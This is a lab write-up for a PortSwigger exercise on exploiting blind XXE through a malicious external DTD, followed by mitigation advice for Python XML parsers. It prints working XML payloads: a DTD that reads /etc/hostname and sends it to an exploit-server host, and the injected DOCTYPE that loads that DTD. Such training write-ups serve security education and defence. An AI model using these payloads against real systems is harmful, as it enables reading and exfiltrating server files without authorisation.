# PortSwigger Lab: Exploiting blind XXE to exfiltrate data using a malicious external DTD

## Lab Description

* **Platform:** PortSwigger Web Security Academy
* **Difficulty:** Practitioner
* **Objective:** Exploit a blind XXE vulnerability to exfiltrate the contents of the `/etc/hostname` file using a malicious external DTD and out-of-band (OOB) data exfiltration.

## Vulnerability Analysis

The application's "Check stock" feature parses user-supplied XML but does not display the result in the response (blind XXE). The XML parser is configured with external entity resolution enabled, allowing an attacker to define a custom external DTD. Unlike the previous lab (Apprentice level), the parsed data is not reflected back in the response, requiring an out-of-band (OOB) exfiltration technique via parameter entities to retrieve the file contents.

## Exploitation Steps

1. Opened the lab in the browser and triggered the "Check stock" feature.
2. Captured the `POST` request in DevTools (Network tab). The request body was an XML document:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>2</productId><storeId>1</storeId></stockCheck>
   ```
3. Created a malicious DTD file (`/exploit.dtd`) on the provided exploit server with parameter entities to read `/etc/hostname` and exfiltrate it via an HTTP request:
   ```xml
   <!ENTITY % file SYSTEM "file:///etc/hostname">
   <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://exploit-0a0100330393587082e3871f01060054.exploit-server.net/?x=%file;'>">
   %eval;
   %exfil;
   ```
4. Sent a modified request from the browser console using `fetch`, injecting a `DOCTYPE` with an external entity pointing to the malicious DTD:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE stockCheck [
     <!ENTITY % xxe SYSTEM "http://exploit-0a0100330393587082e3871f01060054.exploit-server.net/exploit.dtd">
     %xxe;
   ]>
   <stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
   ```
5. The server parsed the document, loaded the external DTD, expanded the parameter entities, and issued an HTTP request to the exploit server with the contents of `/etc/hostname` in the query parameter `x`.
6. Retrieved the hostname value (`e6402374c09a`) from the exploit server logs and submitted it via the "Submit solution" form to solve the lab.

## Evidence

### Malicious DTD on Exploit Server
![Malicious DTD on Exploit Server](screenshots/08-xxe-exploit-server-dtd.png)

### Payload via fetch() in Browser Console
![Payload via fetch() in Browser Console](screenshots/09-xxe-fetch-console.png)

### Exfiltration Log on Exploit Server
![Exfiltration Log on Exploit Server](screenshots/10-xxe-exfiltration-log.png)

### Lab Solved
![Lab Solved](screenshots/11-xxe-lab-solved.png)

## Mitigation

To prevent blind XXE with OOB exfiltration, the XML parser must disable external entity and DTD processing entirely. For Python this means using a hardened parser configuration, e.g. `defusedxml` or `lxml` with `resolve_entities=False` and `no_network=True`. Since Python 3.7.1, `xml.etree.ElementTree` also refuses external entities by default — vulnerable setups usually arise from explicitly re-enabling them or from using parsers/libraries with insecure defaults.

> **Note:** Disabling entity resolution does not protect against attacks that do not rely on DTD entities, such as XInclude injection — covered in a separate lab.
